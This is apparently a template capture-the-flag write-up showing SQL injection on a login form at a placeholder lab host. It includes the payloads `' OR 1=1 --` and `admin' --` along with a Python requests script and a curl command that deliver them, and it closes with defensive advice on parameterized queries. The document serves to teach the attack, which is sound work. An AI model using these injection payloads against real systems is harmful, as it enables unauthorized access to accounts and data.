## TL;DR

Example write-up to show the layout. A login form concatenates user input into a SQL query, so a classic `' OR 1=1 --` gets you in.

## Challenge

> *Our new admin panel is totally secure. Probably.*
> `http://challenge.example:8080`

## Recon

The login form posts `username` and `password`. Sending a single quote returns a 500 with a SQLite error, which is a strong hint.

| Input | Response |
|-------|----------|
| `admin` / `admin` | 401 |
| `'` / `x` | 500 `unrecognized token` |

## Exploitation

```python
import requests

URL = "http://challenge.example:8080/login"
payload = {"username": "admin' --", "password": "x"}
r = requests.post(URL, data=payload)
print(r.text)
```

```bash
curl -s -X POST http://challenge.example:8080/login \
  -d "username=admin' --&password=x"
```

## Flag

`FLAG{this_is_only_an_example}`

## Takeaways

- Always use parameterized queries.
- Error messages leak a lot about the backend.
